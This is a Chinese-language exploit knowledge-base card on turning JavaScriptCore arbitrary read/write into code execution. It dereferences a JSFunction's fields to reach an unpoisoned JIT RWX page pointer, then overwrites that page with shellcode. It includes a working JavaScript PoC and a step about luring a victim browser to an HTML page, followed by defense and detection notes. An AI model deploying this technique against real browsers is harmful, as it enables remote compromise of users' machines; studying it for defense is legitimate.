---
id: binary-pwn-browser-jsc-jsfunction-unpoisoned-jit-pointer-shellcode-overwrite
title: JavaScriptCore 任意读写到代码执行：逐级解引用 JSFunction 对象（+0x18→+0x18→+0x18→+0x28）取未中毒的 JIT RWX 页指针，在 JIT 页 +32 处覆写 shellcode 并调用函数触发
type: scenario
domain: binary
path: binary/pwn/browser
technique: jsc-jsfunction-unpoisoned-jit-pointer-shellcode-overwrite
tags:
- browser
- javascriptcore
- jsc
- webkit
- jit
- rwx
- shellcode
- arbitrary-read-write
- pointer-poisoning
- spectre
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1454
  verified_at: '2026-12-21T04:46:57+08:00'
  notes: 已对照原文及图 03 核对：JSFunction +0x18→+0x18→+0x18→+0x28 四级解引用取未中毒 JIT 页指针（add(3*8)×3 + add(5*8)），在 jitaddr+32 写 0xcc shellcode 后调用触发 Trace/breakpoint trap；PoC 与原文一致，图 03 输出与卡内示例一致。
url: /docs/binary/pwn/browser/binary-pwn-browser-jsc-jsfunction-unpoisoned-jit-pointer-shellcode-overwrite/
draft: false
kb_aliases:
- JSC JIT RWX shellcode
- JavaScriptCore JIT 页覆写
- JSFunction 取 JIT 代码页指针
- 指针中毒 pointer poisoning 后取 JIT 指针
- Spectre 指针中毒与 JIT 指针
- JIT 页 +32 写 shellcode
- addrof(jit) +0x18 解引用链
---

## 一句话结论

拿到 JavaScriptCore 任意地址读写后：定义一个会被 JIT 编译的 JS 函数并反复调用使其编译为机器码；用 addrof 取该 JSFunction 对象地址，按 `read64(addrof(jit)+0x18)` → `+0x18` → `+0x18` → `+0x28` 四层解引用找到指向 JIT 页的指针——WebKit 自 2018 年初为 Spectre 引入了 JS 指针“中毒（pointer poisoning）”缓解，浅层指针是中毒过的，必须沿对象内部字段链深入取未中毒的原始 JIT 指针；再把 shellcode 写到 JIT 页偏移 32（0x20）处（保留函数入口序言、避免压坏邻近 JIT 代码），调用该函数即进入被覆盖的 JIT 页执行。

## 原理

- **JIT 页可执行**：原文所处时期 macOS 桌面端 WebKit 浏览器中的 JavaScriptCore 仍使用 RWX 权限的 JIT 页面；把 JIT 函数编译出的机器码覆盖掉即可获得代码执行，无需 ROP/mprotect。
- **先触发 JIT 编译**：JIT 只在函数被反复调用（变热）后编译。原文构造一个含大量随机浮点运算的 `jit(x)` 函数并反复调用，确保其逻辑已被编译进 RWX 的 JIT 页（注释：Make sure the JIT function has been compiled）。
- **从 JSFunction 对象找 JIT 页指针**：JIT 代码页指针藏在 JSFunction 对象内部（C++ 侧结构）中；原文用任意读逐级解引用：`addrof(jit)+0x18` 读出 p1，`p1+0x18` 得 p2，`p2+0x18` 得 p3，`p3+0x28` 得 JIT 页地址（代码中即 add(3*8) 三次、最后 add(5*8)）。截图输出 `Jit page addr = 0x00007f8c3f0ff660`，形态符合 JIT 代码页。
- **指针中毒（Spectre 缓解）**：2018 年 1 月初 WebKit 为缓解 Spectre 给 JS 指针加了“中毒”补丁，使投机执行不易拿到有用指针。该补丁的用意不是防“已有任意读写”的攻击者，所以对象内部深处的 C++ 结构里仍有未中毒的原始指针；做法是不直接使用 JSValue 形态的浅层指针，而是沿字段链深入，取出未中毒的 JIT 指针。
- **为什么写 +32**：JIT 页里放着多个已编译函数，一次写太多会“粉碎”邻近 JIT 函数导致系统不稳定；原文把 shellcode 写到 `jitaddr+32`（保留函数入口序言），并先用 4 字节 `0xcc`（INT3）验证：调用 `jit()` 命中 `Trace/breakpoint trap` 即证明已获得可控代码执行。
- **触发**：换成真正的 shellcode 后调用 `jit()`，执行流进入被覆盖的 JIT 页。

## 触发条件

- 已有 JavaScriptCore 的任意地址读写原语（如 [[binary-pwn-browser-jsc-fake-typedarray-structureid-spray-arb-rw]] 产出的 prims）。
- JIT 已启用且 JIT 代码页为 RWX（原文为 2018 年 macOS 桌面端 WebKit 浏览器/JavaScriptCore 的现状；Ubuntu 16.04 上的 jsc-release 也验证通过）。
- 能通过重复调用让目标函数完成 JIT 编译。
- 引擎已带指针中毒缓解时，需按对象内部字段链读取未中毒指针，不能直接用浅层 JSValue 指针。

## 利用步骤

1. 构造“够大”的 JIT 函数（原文加了随机浮点运算把 JIT 函数撑大）并反复调用确保编译。
2. `p1 = prims.read64(prims.addrof(jit).add(0x18))`；`p2 = read64(p1+0x18)`；`p3 = read64(p2+0x18)`；`jitaddr = read64(p3+0x28)`。
3. `prims.set(jitaddr.add(32), [0xcc,0xcc,0xcc,0xcc])` 先验证，调用 `jit()` 触发 `Trace/breakpoint trap`。
4. 换成真正的 shellcode（控制长度，不要盖到邻近 JIT 函数），再调用 `jit()` 执行。
5. 稳定性调优：原文整链在 2017 款 13 寸便携机（i5）上测试 1000+ 次成功率约 95%，另一台 i7 机型 4 次中 3 次成功（失败一次疑为竞争条件）；最终把 JS 包进 HTML 页面，诱使受害桌面浏览器访问即可远程触发。

## PoC

```javascript
// 前提：prims.addrof / prims.read64 / prims.set 来自任意读写原语

// 让函数被 JIT 编译（原文注释：加入随机垃圾运算把 JIT 函数撑大）
let jit = function(x) {
    var j = []; j[0] = 0x6323634;
    return x*5 + x - x*x / 0x2342513426
         + (x - x + 0x85720642*(x + 3 - x/x + 0x41424344)/0x41424344) + j[0];
};
jit(); jit(); jit();   // 原文片段：重复调用，确保 JIT 函数已编译

// 逐级解引用 JSFunction 对象，取未中毒（non-poisoned）的 JIT 页指针
let jitaddr = prims.read64(
    prims.read64(
        prims.read64(
            prims.read64(prims.addrof(jit).add(3*8)).add(3*8)
        ).add(3*8)
    ).add(5*8)
);
// 输出示例：Jit page addr = 0x00007f8c3f0ff660

// 先写 INT3 验证：调用后被 JIT 执行会触发 SIGTRAP
prims.set(jitaddr.add(32), [0xcc, 0xcc, 0xcc, 0xcc]);
jit();   // Trace/breakpoint trap
```

## 变体与关联

- **关联（同系列上一步）**：[[binary-pwn-browser-jsc-fake-typedarray-structureid-spray-arb-rw]]——相对越界读写经 addrof/fakeobj 与伪造 TypedArray 升级为任意读写。
- **关联（JSC 同族链的 JIT 收尾）**：[[binary-pwn-browser-jsc-boxdouble-purifynan-fakeobj-jit-rwx]]（另一入口的 JSC 链，函数对象字段链为 +0x18/+0x8/+0x10，把 shellcode 写入 RWX 页并调用）、[[binary-pwn-browser-webkit-cve-2020-9802-arithnegate-cse-oob-jit-shellcode]]（JIT 代码区写 shellcode）、[[binary-pwn-browser-webkit-cve-2018-4441-shiftcount-arraystorage-oob-wasm-shellcode]]（同为 JSC，但收尾走 wasm RWX 代码页）。
- **关联（其它引擎同类收尾）**：[[binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode]]（V8 覆写 RWX JIT 代码页）。
- **变体**：JSC 也支持 WebAssembly，可改走 wasm 实例的 RWX 代码页（见上列 JSC wasm 卡）；若目标引擎已做 JIT 硬化（代码页不可写），需改走 mprotect/ROP 或 wasm。
- **边界**：解引用偏移链依赖具体 JSC 版本与构建（原文在 Ubuntu 16.04 的 jsc-release 与 2017 款 13 寸便携机上验证），换版本需重新定位；指针中毒是否存在改变所需链深度；原文以 4 字节 INT3（0xcc）作为 shellcode 验证代码执行，完整 shellcode 未在正文展开；沙箱逃逸不在本文范围。

## 检测与防御

- **防御**：JIT 页启用 W^X（写入期可写、执行期只读，或双映射），取消 RWX 的 JIT 页；启用引擎沙箱与代码完整性；指针中毒类缓解可增加侧信道难度（但不阻止任意读写后的内部指针读取）；及时修复内存破坏漏洞。
- **检测**：进程内匿名 RWX 映射或对已执行页的写入；JIT 页上出现 0xcc 或非常规字节序列、从 JIT 区域触发 SIGTRAP/异常；崩溃报告中 JIT 页被改写、出现非编译器产物的 shellcode 特征。
